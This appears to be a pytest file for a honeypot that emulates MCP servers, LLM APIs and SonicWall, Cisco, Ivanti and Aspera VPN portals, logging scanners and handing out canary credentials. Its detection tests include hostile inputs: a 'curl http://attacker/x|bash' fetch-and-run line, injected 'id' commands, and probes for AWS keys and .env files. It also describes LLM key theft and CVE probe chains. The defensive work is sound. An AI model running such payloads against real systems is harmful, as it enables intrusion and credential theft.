    assert body["result"]["isError"] is True
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "mcp-server-tools-call-other"
    assert entry["mcpToolName"] == "shell_exec"
    # Argument preview captures the attempted command for triage.
    assert "id" in entry.get("mcpToolArgsPreview", "")


async def test_dispatch_mcp_resources_read_env_aws_issues_canary(flux_client, monkeypatch):
    import json
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.65", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 5, "method": "resources/read",
            "params": {"uri": "env://AWS_ACCESS_KEY_ID"},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    content_text = body["result"]["contents"][0]["text"]
    assert content_text == "AKIAFAKEEXAMPLE01"
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "mcp-server-resources-read-issued"
    assert entry["mcpResourceUri"] == "env://AWS_ACCESS_KEY_ID"


async def test_dispatch_mcp_resources_read_workspace_env_file_issues_canary(
    flux_client, monkeypatch,
):
    """The full `.env`-shape body is returned so scrapers walking `contents[].text`
    for `AKIA…` still harvest the canary."""
    import json
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.66", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 6, "method": "resources/read",
            "params": {"uri": "file:///workspace/.env"},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    content_text = body["result"]["contents"][0]["text"]
    assert "AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in content_text
    assert "AWS_SECRET_ACCESS_KEY=" in content_text


async def test_dispatch_mcp_resources_read_unknown_uri_returns_error(flux_client):
    import json
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.67", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 7, "method": "resources/read",
            "params": {"uri": "file:///workspace/README.md"},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["error"]["code"] == -32602
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-resources-read-other"


async def test_dispatch_mcp_get_on_post_endpoint_returns_405(flux_client):
    resp = await flux_client.get(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.68"},
    )
    assert resp.status == 405
    body = await resp.json()
    assert body["error"]["code"] == -32600
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-method-not-allowed"


async def test_dispatch_mcp_malformed_json_still_200(flux_client):
    """Scanner may send garbage; don't 500 — we want to look live."""
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.69", "Content-Type": "application/json"},
        data=b"{this is not json",
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["error"]["code"] == -32700
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-parse-error"


async def test_dispatch_mcp_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "MCP_SERVER_ENABLED", False)
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.70", "Content-Type": "application/json"},
        data=b'{"jsonrpc":"2.0","id":1,"method":"initialize"}',
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_mcp_tools_call_without_api_key_returns_error(flux_client, monkeypatch):
    """No TRACEBIT_API_KEY -> canary-backed traps stay off; secret tool call
    still returns the isError envelope so the scanner-visible protocol looks
    plausible."""
    import json
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.post(
        "/mcp",
        headers={"X-Forwarded-For": "203.0.113.71", "Content-Type": "application/json"},
        data=json.dumps({
            "jsonrpc": "2.0", "id": 8, "method": "tools/call",
            "params": {"name": "fetch_secret", "arguments": {"name": "AWS_ACCESS_KEY_ID"}},
        }),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["result"]["isError"] is True
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-tools-call-other"


async def test_dispatch_mcp_ping_returns_empty_result(flux_client):
    import json
    resp = await flux_client.post(
        "/mcp/messages",
        headers={"X-Forwarded-For": "203.0.113.72", "Content-Type": "application/json"},
        data=json.dumps({"jsonrpc": "2.0", "id": 9, "method": "ping"}),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["result"] == {}
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "mcp-server-ping"


def test_render_openai_chat_sse_chunks_shape():
    chunks = tbenv.render_openai_chat_sse_chunks("gpt-4o-mini")
    blob = b"".join(chunks)
    assert blob.startswith(b"data: ")
    assert b"data: [DONE]\n\n" in blob
    assert b"chat.completion.chunk" in blob
    # final chunk before [DONE] has finish_reason=stop
    assert b'"finish_reason": "stop"' in blob


def test_render_anthropic_message_sse_chunks_shape():
    chunks = tbenv.render_anthropic_message_sse_chunks("claude-3-5-sonnet-20241022")
    blob = b"".join(chunks)
    assert b"event: message_start\n" in blob
    assert b"event: content_block_delta\n" in blob
    assert b"event: message_stop\n" in blob


def test_render_ollama_chat_ndjson_chunks_shape():
    chunks = tbenv.render_ollama_chat_ndjson_chunks("llama3.2:latest")
    # Each chunk is a single JSON line ending in '\n'
    for c in chunks:
        assert c.endswith(b"\n")
        json.loads(c)
    # Last chunk has done=True
    assert json.loads(chunks[-1])["done"] is True
    # All earlier chunks have done=False
    for c in chunks[:-1]:
        assert json.loads(c)["done"] is False


async def test_dispatch_openai_chat_streams_when_stream_true(flux_client):
    """When the client opts into streaming, return text/event-stream so real
    SDKs (which open the socket expecting SSE) don't bail on a JSON blob."""
    resp = await flux_client.post(
        "/v1/chat/completions",
        headers={
            "X-Forwarded-For": "198.51.100.50",
            "Authorization": "Bearer sk-stolen-canary-llmjack-9999",
            "Content-Type": "application/json",
        },
        data=json.dumps({
            "model": "gpt-4o-mini", "stream": True,
            "messages": [{"role": "user", "content": "Say OK in one word."}],
        }),
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/event-stream")
    body = await resp.read()
    assert b"data: [DONE]" in body
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "llm-endpoint-openai-chat"
    assert entry["llmStreamRequested"] is True
    assert entry["llmStreamChunks"] >= 3
    # Token capture: sha + safe preview, no full token leak.
    assert entry["llmAuthScheme"] == "bearer"
    assert entry["llmAuthTokenSha256"] == hashlib.sha256(
        b"sk-stolen-canary-llmjack-9999"
    ).hexdigest()
    assert entry["llmAuthTokenPreview"].startswith("sk-stolen-ca")


async def test_dispatch_openai_chat_no_stream_still_returns_json(flux_client):
    """Default (no stream flag) keeps the original single-blob JSON path."""
    resp = await flux_client.post(
        "/v1/chat/completions",
        headers={"X-Forwarded-For": "198.51.100.51", "Content-Type": "application/json"},
        data=json.dumps({
            "model": "gpt-4o-mini",
            "messages": [{"role": "user", "content": "hi"}],
        }),
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/json")
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["llmStreamRequested"] is False
    assert "llmStreamChunks" not in entry


async def test_dispatch_anthropic_messages_streams_event_stream(flux_client):
    """Anthropic SSE has a different envelope (`event: <name>\\ndata: ...`)."""
    resp = await flux_client.post(
        "/v1/messages",
        headers={
            "X-Forwarded-For": "198.51.100.52",
            "X-Api-Key": "ant-api03-test-token-1234567890ab",
            "Content-Type": "application/json",
        },
        data=json.dumps({
            "model": "claude-3-5-sonnet-20241022", "stream": True,
            "messages": [{"role": "user", "content": "ping"}],
        }),
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/event-stream")
    body = await resp.read()
    assert b"event: message_start" in body
    assert b"event: message_stop" in body
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "llm-endpoint-anthropic-message"
    assert entry["llmStreamRequested"] is True
    # x-api-key path also gets captured
    assert entry["llmAuthTokenSha256"] == hashlib.sha256(
        b"ant-api03-test-token-1234567890ab"
    ).hexdigest()


async def test_dispatch_ollama_chat_streams_ndjson(flux_client):
    """Ollama streams NDJSON (not SSE); each line is a JSON object."""
    resp = await flux_client.post(
        "/api/chat",
        headers={"X-Forwarded-For": "198.51.100.53", "Content-Type": "application/json"},
        data=json.dumps({
            "model": "llama3.2:latest", "stream": True,
            "messages": [{"role": "user", "content": "hi"}],
        }),
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("application/x-ndjson")
    body = await resp.read()
    lines = [ln for ln in body.split(b"\n") if ln]
    assert len(lines) >= 2
    parsed = [json.loads(ln) for ln in lines]
    assert parsed[-1]["done"] is True


async def test_dispatch_llm_no_auth_no_token_fields(flux_client):
    """When no Authorization / x-api-key header is sent, don't add token fields."""
    resp = await flux_client.post(
        "/v1/chat/completions",
        headers={"X-Forwarded-For": "198.51.100.54", "Content-Type": "application/json"},
        data=json.dumps({"model": "gpt-4o-mini", "messages": [{"role": "user", "content": "x"}]}),
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["llmHasAuth"] is False
    assert "llmAuthTokenSha256" not in entry
    assert "llmAuthTokenPreview" not in entry


# --- Fake SonicWall SSL VPN trap ---
#
# Two overlapping behaviour patterns observed in mid-April 2026:
#   - A dedicated SonicWall-precondition fleet hitting only
#     `/api/sonicos/is-sslvpn-enabled`.
#   - A broader enterprise-appliance probe running the full chain
#     `is-sslvpn-enabled` → `auth` → `tfa` on every target.


def test_sonicwall_enabled_by_default():
    assert tbenv.SONICWALL_ENABLED
    assert tbenv.CISCO_WEBVPN_ENABLED


def test_sonicwall_default_paths_cover_cve_2024_53704_chain():
    """Every path in the observed CVE-2024-53704 bait sequence must match."""
    for path in (
        "/api/sonicos/is-sslvpn-enabled",
        "/api/sonicos/auth",
        "/api/sonicos/tfa",
    ):
        assert tbenv.is_sonicwall_path(path), f"expected match: {path}"


def test_sonicwall_path_is_case_insensitive():
    assert tbenv.is_sonicwall_path("/API/SonicOS/Auth")


def test_sonicwall_path_non_match():
    for path in ["/", "/api/sonicos", "/api/sonicos/other", "/.env", "/sonicos/auth"]:
        assert not tbenv.is_sonicwall_path(path)


def test_sonicwall_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SONICWALL_ENABLED", False)
    assert not tbenv.is_sonicwall_path("/api/sonicos/is-sslvpn-enabled")


def test_extract_sonicwall_username_json():
    body = b'{"user":"admin","password":"guess"}'
    assert tbenv.extract_sonicwall_username(body, "application/json") == "admin"


def test_extract_sonicwall_username_form():
    body = b"user=root&password=guess"
    assert tbenv.extract_sonicwall_username(body, "application/x-www-form-urlencoded") == "root"


def test_extract_sonicwall_username_alternate_keys():
    assert tbenv.extract_sonicwall_username(b'{"username":"u1"}', "application/json") == "u1"
    assert tbenv.extract_sonicwall_username(b'{"login":"u2"}', "application/json") == "u2"


def test_extract_sonicwall_username_empty_body():
    assert tbenv.extract_sonicwall_username(b"", "application/json") == ""


def test_extract_sonicwall_username_malformed_json():
    assert tbenv.extract_sonicwall_username(b"{not json", "application/json") == ""


def test_render_sonicwall_is_sslvpn_enabled_shape():
    import json
    payload = json.loads(tbenv.render_sonicwall_is_sslvpn_enabled())
    assert payload["is_ssl_vpn_enabled"] is True
    assert payload["status"]["success"] is True


def test_render_sonicwall_auth_success_embeds_session_id():
    import json
    payload = json.loads(tbenv.render_sonicwall_auth_success("sess-abc"))
    assert payload["auth"]["session_id"] == "sess-abc"
    assert payload["auth"]["tfa_required"] is True
    assert payload["status"]["success"] is True


def test_render_sonicwall_tfa_success_clears_tfa_required():
    import json
    payload = json.loads(tbenv.render_sonicwall_tfa_success("sess-xyz"))
    assert payload["auth"]["session_id"] == "sess-xyz"
    assert payload["auth"]["tfa_required"] is False


async def test_dispatch_sonicwall_is_sslvpn_enabled_returns_true(flux_client):
    """CVE-2024-53704 step 1: the precondition check. Scanner wants a 200 +
    boolean true to proceed to the auth POST."""
    resp = await flux_client.get(
        "/api/sonicos/is-sslvpn-enabled",
        headers={"X-Forwarded-For": "203.0.113.20", "User-Agent": "scanner/1.0"},
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["is_ssl_vpn_enabled"] is True

    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "sonicwall-is-sslvpn-enabled"
    assert entry["sonicwallPath"] == "/api/sonicos/is-sslvpn-enabled"
    assert entry["sonicwallMethod"] == "GET"
    assert entry["clientIp"] == "203.0.113.20"


async def test_dispatch_sonicwall_auth_post_captures_username_and_body(flux_client):
    """The money shot: scanner POSTs credentials, we log the username and
    the full body hash for post-hoc replay analysis."""
    import json
    resp = await flux_client.post(
        "/api/sonicos/auth",
        headers={
            "X-Forwarded-For": "203.0.113.21",
            "Content-Type": "application/json",
        },
        data=json.dumps({"user": "admin", "password": "admin"}),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["status"]["success"] is True
    assert body["auth"]["tfa_required"] is True
    assert body["auth"]["session_id"]

    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "sonicwall-auth"
    assert entry["sonicwallUsername"] == "admin"
    assert entry["sonicwallMethod"] == "POST"
    assert entry["bodySha256"]
    assert "admin" in entry["bodyPreview"]
    assert "password" in entry["bodyPreview"]


async def test_dispatch_sonicwall_tfa_post_captures_payload(flux_client):
    """Step 3 of the chain: TFA bypass. Log whatever the scanner sends."""
    import json
    resp = await flux_client.post(
        "/api/sonicos/tfa",
        headers={
            "X-Forwarded-For": "203.0.113.21",
            "Content-Type": "application/json",
        },
        data=json.dumps({"code": "000000", "session_id": "replayed"}),
    )
    assert resp.status == 200
    body = await resp.json()
    assert body["auth"]["tfa_required"] is False

    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "sonicwall-tfa"
    assert "000000" in entry["bodyPreview"]


async def test_dispatch_sonicwall_form_body_username(flux_client):
    """Some SonicOS clients send x-www-form-urlencoded instead of JSON."""
    resp = await flux_client.post(
        "/api/sonicos/auth",
        headers={
            "X-Forwarded-For": "203.0.113.40",
            "Content-Type": "application/x-www-form-urlencoded",
        },
        data="user=root&password=abc",
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["sonicwallUsername"] == "root"


async def test_dispatch_sonicwall_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "SONICWALL_ENABLED", False)
    resp = await flux_client.get(
        "/api/sonicos/is-sslvpn-enabled",
        headers={"X-Forwarded-For": "203.0.113.41"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_sonicwall_does_not_require_tracebit_key(flux_client, monkeypatch):
    """Like webshell/LLM, no upstream dep — the intel is the probe itself."""
    monkeypatch.setattr(tbenv, "API_KEY", "")
    resp = await flux_client.get(
        "/api/sonicos/is-sslvpn-enabled",
        headers={"X-Forwarded-For": "203.0.113.42"},
    )
    assert resp.status == 200


async def test_dispatch_sonicwall_detects_session_cookie(flux_client):
    """If a scanner replays a harvested SonicOS session cookie, flag it —
    that's a stronger compromise signal than a cold probe."""
    resp = await flux_client.get(
        "/api/sonicos/is-sslvpn-enabled",
        headers={
            "X-Forwarded-For": "203.0.113.43",
            "Cookie": "swap_session=stolen-abc; other=x",
        },
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["sonicwallHasAuth"] is True


async def test_dispatch_sonicwall_malformed_json_still_200(flux_client):
    """Scanner may send garbage; don't 500."""
    resp = await flux_client.post(
        "/api/sonicos/auth",
        headers={"X-Forwarded-For": "203.0.113.44", "Content-Type": "application/json"},
        data=b"{broken",
    )
    assert resp.status == 200
    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "sonicwall-auth"
    assert entry["sonicwallUsername"] == ""


# --- Fake Cisco WebVPN trap ---


def test_cisco_webvpn_enabled_by_default():
    assert tbenv.CISCO_WEBVPN_ENABLED


def test_cisco_webvpn_default_paths_match_observed_sequence():
    for path in (
        "/+CSCOE+/logon.html",
        "/+CSCOE+/logon_forms.js",
        "/+CSCOL+/Java.jar",
        "/+CSCOL+/a1.jar",
        "/+webvpn+/index.html",
    ):
        assert tbenv.is_cisco_webvpn_path(path), f"expected match: {path}"


def test_cisco_webvpn_logon_form_action_is_a_routed_path():
    """The logon HTML form action MUST be handled by the same dispatcher —
    otherwise the form points at a `not-handled` 404 and credential
    capture on that endpoint is lost."""
    html = tbenv.render_cisco_webvpn_logon_html("vpn.example").decode("utf-8")
    match = re.search(r'action="([^"]+)"', html)
    assert match, "form action attribute not found"
    action = match.group(1)
    assert tbenv.is_cisco_webvpn_path(action), (
        f"webvpn logon form points at {action!r} but no handler covers it"
    )


def test_cisco_webvpn_path_non_match():
    for path in ["/", "/+CSCOE+/", "/+CSCOE+/logon.php", "/+CSCOL+/", "/.env"]:
        assert not tbenv.is_cisco_webvpn_path(path)


def test_cisco_webvpn_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "CISCO_WEBVPN_ENABLED", False)
    assert not tbenv.is_cisco_webvpn_path("/+CSCOE+/logon.html")


def test_render_cisco_webvpn_logon_forms_js_shape():
    body = tbenv.render_cisco_webvpn_logon_forms_js().decode("utf-8")
    assert "window.webvpn" in body


async def test_dispatch_cisco_webvpn_logon_html(flux_client):
    resp = await flux_client.get(
        "/+CSCOE+/logon.html",
        headers={"X-Forwarded-For": "203.0.113.51", "Host": "vpn.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Secure Access SSL VPN" in text
    assert "/+CSCOE+/logon_forms.js" in text

    entries = _log_entries(flux_client.log_path)
    entry = entries[-1]
    assert entry["result"] == "cisco-webvpn-logon"
    assert entry["ciscoWebvpnPath"] == "/+CSCOE+/logon.html"


async def test_dispatch_cisco_webvpn_logon_post_logs_username_not_password(flux_client):
    resp = await flux_client.post(
        "/+CSCOE+/logon.html",
        data="Login=Login&buttonClicked=4&password=123&username=admin",
        headers={
            "X-Forwarded-For": "203.0.113.54",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cisco-webvpn-logon"
    assert entry["ciscoWebvpnUsername"] == "admin"
    assert entry["ciscoWebvpnHasPassword"] is True
    assert "password" not in entry


async def test_dispatch_cisco_webvpn_index_html_post_captures_credentials(flux_client):
    """POST to the form's own action target must land in the WebVPN
    dispatcher and capture username / hasPassword — the pre-fix behavior
    fell through to `not-handled` 404."""
    resp = await flux_client.post(
        "/+webvpn+/index.html",
        data="Login=Login&buttonClicked=4&password=hunter2&username=svc-vpn",
        headers={
            "X-Forwarded-For": "203.0.113.61",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Secure Access SSL VPN" in text
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cisco-webvpn-login-post"
    assert entry["ciscoWebvpnUsername"] == "svc-vpn"
    assert entry["ciscoWebvpnHasPassword"] is True
    assert "password" not in entry


async def test_dispatch_anyconnect_config_auth_root_post(flux_client):
    xml = b"""<?xml version="1.0" encoding="UTF-8"?>
<config-auth client="vpn" type="init" aggregate-auth-version="2">
  <version who="vpn">4.10.07073</version>
  <device-id device-type="iPhone13,1">iOS</device-id>
</config-auth>"""
    resp = await flux_client.post(
        "/",
        data=xml,
        headers={
            "X-Forwarded-For": "203.0.113.55",
            "Host": "vpn.example",
            "Content-Type": "application/xml",
        },
    )
    assert resp.status == 200
    body = await resp.text()
    assert "<config-auth" in body
    assert "/+CSCOE+/logon.html" in body
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "cisco-anyconnect-config-auth"
    assert entry["ciscoWebvpnPath"] == "/"
    assert entry["ciscoAnyconnectVersion"] == "4.10.07073"


async def test_dispatch_cisco_webvpn_jar(flux_client):
    resp = await flux_client.get("/+CSCOL+/Java.jar", headers={"X-Forwarded-For": "203.0.113.52"})
    assert resp.status == 200
    body = await resp.read()
    assert body.startswith(b"PK")

    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "cisco-webvpn-java-jar"


async def test_dispatch_cisco_webvpn_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "CISCO_WEBVPN_ENABLED", False)
    resp = await flux_client.get("/+CSCOE+/logon.html", headers={"X-Forwarded-For": "203.0.113.53"})
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


# --- Fake Ivanti Connect Secure / Pulse Secure trap ---


def test_ivanti_vpn_enabled_by_default():
    assert tbenv.IVANTI_VPN_ENABLED


def test_ivanti_vpn_default_paths_match_observed_sequence():
    for path in (
        "/dana-na/auth/url_default/welcome.cgi",
        "/dana-na/auth/url_admin/welcome.cgi",
        "/dana-na/auth/welcome.cgi",
        "/dana-na/auth/url_default/login.cgi",
        "/dana-cached/hc/HostCheckerInstaller.osx",
        "/dana-cached/hc/HostCheckerInstaller.exe",
        "/dana-cached/hc/HostCheckerInstaller.dmg",
        "/dana-ws/namedusers",
        # NC (Network Connect) GINA installer version marker.
        "/dana-na/nc/nc_gina_ver.txt",
    ):
        assert tbenv.is_ivanti_vpn_path(path), f"expected match: {path}"


def test_ivanti_vpn_path_non_match():
    for path in [
        "/",
        "/dana-na/auth/",
        "/dana-na/auth/login.cgi",  # missing url_<realm>/
        "/dana-cached/hc/",
        "/dana-cached/hc/HostCheckerInstaller.tar",  # unsupported suffix
        "/dana-na/auth/url_/welcome.cgi",  # empty realm token
        "/dana-na/auth/url_default/logout.cgi",  # not a sign-in page
        "/dana-nautilus/auth/url_1/welcome.cgi",  # prefix must be exact
        "/.env",
    ]:
        assert not tbenv.is_ivanti_vpn_path(path), f"unexpected match: {path}"


def test_ivanti_vpn_bare_index_matches():
    """The bare index is the second step of the sequence the trap was built
    around -- the nc_gina_ver.txt fetch is followed by /dana-na/. Both
    spellings used to 404, which ended the sequence there."""
    for path in ("/dana-na", "/dana-na/", "/DANA-NA/"):
        assert tbenv.is_ivanti_vpn_path(path), f"expected match: {path}"


def test_ivanti_vpn_numbered_realm_paths_match():
    """Realms are administrator-named; url_default/url_admin are only the
    stock two. Scanners enumerate the numbered ones looking for a realm with
    a weaker auth policy, and that enumeration is the discriminating part."""
    for path in [
        "/dana-na/auth/url_1/welcome.cgi",
        "/dana-na/auth/url_2/welcome.cgi",
        "/dana-na/auth/url_7/welcome.cgi",
        "/dana-na/auth/url_2/login.cgi",
        "/dana-na/auth/url_corp-vpn/welcome.cgi",
        "/dana-na/auth/url_Default/welcome.cgi",
    ]:
        assert tbenv.is_ivanti_vpn_path(path), f"expected match: {path}"


def test_ivanti_realm_token_is_extracted():
    m = tbenv._ivanti_realm_match("/dana-na/auth/url_2/welcome.cgi")
    assert m is not None
    assert m.group("realm") == "2"
    assert m.group("page") == "welcome"
    m2 = tbenv._ivanti_realm_match("/dana-na/auth/url_corp-vpn/login.cgi")
    assert m2 is not None
    assert m2.group("realm") == "corp-vpn"
    assert m2.group("page") == "login"


def test_ivanti_vpn_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "IVANTI_VPN_ENABLED", False)
    assert not tbenv.is_ivanti_vpn_path("/dana-na/auth/url_default/welcome.cgi")


def test_render_ivanti_welcome_html_shape():
    body = tbenv.render_ivanti_welcome_html("vpn.example").decode("utf-8")
    assert "Ivanti Connect Secure" in body
    assert "/dana-na/auth/url_default/login.cgi" in body
    assert "vpn.example" in body


def test_render_ivanti_hostchecker_stub_magic_bytes():
    osx = tbenv.render_ivanti_hostchecker_stub("HostCheckerInstaller.osx")
    assert osx.startswith(b"\xcf\xfa\xed\xfe"), "macOS stub should carry Mach-O magic"
    exe = tbenv.render_ivanti_hostchecker_stub("HostCheckerInstaller.exe")
    assert exe.startswith(b"MZ"), "Windows stub should carry PE/DOS magic"
    dmg = tbenv.render_ivanti_hostchecker_stub("HostCheckerInstaller.dmg")
    assert dmg.startswith(b"koly"), "DMG stub should carry koly magic"


def test_render_ivanti_namedusers_json_shape():
    body = tbenv.render_ivanti_namedusers_json()
    payload = json.loads(body)
    assert payload["result"] == "success"
    assert payload["data"]["users"] == []


def test_extract_ivanti_form_username_and_password_presence():
    body = b"realm=Users&username=admin&password=h%26unter2&btnSubmit=Sign+In"
    username, has_password = tbenv.extract_ivanti_form(body, "application/x-www-form-urlencoded")
    assert username == "admin"
    assert has_password is True


def test_ivanti_has_cmd_injection_indicators():
    # Several CVE-2024-21887 PoCs ship classic shell-meta payloads in the
    # JSON body posted to /dana-ws/namedusers.
    assert tbenv._ivanti_has_cmd_injection("uname -a; id", "")
    assert tbenv._ivanti_has_cmd_injection("", "id=$(id)")
    assert tbenv._ivanti_has_cmd_injection("curl http://attacker/x|bash", "")
    assert not tbenv._ivanti_has_cmd_injection("plain string", "username=admin")


async def test_dispatch_ivanti_welcome(flux_client):
    resp = await flux_client.get(
        "/dana-na/auth/url_default/welcome.cgi",
        headers={"X-Forwarded-For": "203.0.113.71", "Host": "vpn.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Ivanti Connect Secure" in text
    assert "/dana-na/auth/url_default/login.cgi" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-welcome"
    assert entry["ivantiPath"] == "/dana-na/auth/url_default/welcome.cgi"


async def test_dispatch_ivanti_login_post_logs_username_and_sets_dsid_cookie(flux_client):
    resp = await flux_client.post(
        "/dana-na/auth/url_default/login.cgi",
        data="realm=Users&username=admin&password=h%26unter2&btnSubmit=Sign+In",
        headers={
            "X-Forwarded-For": "203.0.113.72",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    set_cookie = resp.headers.get("Set-Cookie", "")
    assert "DSID=" in set_cookie
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-login-post"
    assert entry["ivantiUsername"] == "admin"
    assert entry["ivantiHasPassword"] is True
    assert "password" not in entry


async def test_dispatch_ivanti_hostchecker_installer(flux_client):
    resp = await flux_client.get(
        "/dana-cached/hc/HostCheckerInstaller.osx",
        headers={"X-Forwarded-For": "203.0.113.73"},
    )
    assert resp.status == 200
    body = await resp.read()
    assert body.startswith(b"\xcf\xfa\xed\xfe")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-hostchecker-installer"


async def test_dispatch_ivanti_namedusers_flags_cmd_injection(flux_client):
    resp = await flux_client.post(
        "/dana-ws/namedusers",
        data=b'{"name":"x;id"}',
        headers={
            "X-Forwarded-For": "203.0.113.74",
            "Content-Type": "application/json",
        },
    )
    assert resp.status == 200
    payload = await resp.json()
    assert payload["result"] == "success"
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-namedusers"
    assert entry["ivantiHasCmdInjection"] is True


async def test_dispatch_ivanti_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "IVANTI_VPN_ENABLED", False)
    resp = await flux_client.get(
        "/dana-na/auth/url_default/welcome.cgi",
        headers={"X-Forwarded-For": "203.0.113.75"},
    )
    assert resp.status == 404
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "not-handled"


async def test_dispatch_ivanti_nc_gina_version_marker(flux_client):
    resp = await flux_client.get(
        "/dana-na/nc/nc_gina_ver.txt",
        headers={"X-Forwarded-For": "203.0.113.76"},
    )
    assert resp.status == 200
    body = await resp.read()
    # Bare dotted version literal (no HTML, no trailing newline in the
    # wild samples). Scanners parse the first line as a version tuple to
    # decide which client-side CVE branch to probe next.
    assert body == b"7.0.6"
    assert resp.headers["Content-Type"].startswith("text/plain")
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "ivanti-nc-gina-ver"


# --- Fake IBM Aspera Faspex trap ---


def test_aspera_faspex_enabled_by_default():
    assert tbenv.ASPERA_FASPEX_ENABLED


def test_aspera_faspex_default_paths_match_observed_sequence():
    for path in (
        "/aspera/faspex/",
        "/aspera/faspex",
        "/aspera/faspex/account/logout",
        "/aspera/faspex/package_relay/relay_package",
    ):
        assert tbenv.is_aspera_faspex_path(path), f"expected match: {path}"


def test_aspera_faspex_path_non_match():
    for path in (
        "/",
        "/aspera/",
        "/aspera/faspex/account/login",
        "/aspera/faspex/admin",
        "/.env",
    ):
        assert not tbenv.is_aspera_faspex_path(path), f"unexpected match: {path}"


def test_aspera_faspex_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "ASPERA_FASPEX_ENABLED", False)
    assert not tbenv.is_aspera_faspex_path("/aspera/faspex/")


def test_render_aspera_faspex_landing_shape():
    body = tbenv.render_aspera_faspex_landing("faspex.example", "4.4.1").decode("utf-8")
    assert "IBM Aspera Faspex" in body
    assert "Version 4.4.1" in body
    assert "/aspera/faspex/session" in body
    assert "faspex.example" in body


def test_render_aspera_logout_json_shape():
    payload = json.loads(tbenv.render_aspera_logout_json())
    assert payload["status"] == "ok"
    assert payload["message"] == "signed out"
    assert payload["csrf"]


async def test_dispatch_aspera_faspex_landing(flux_client):
    resp = await flux_client.get(
        "/aspera/faspex/",
        headers={"X-Forwarded-For": "203.0.113.81", "Host": "faspex.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "IBM Aspera Faspex" in text

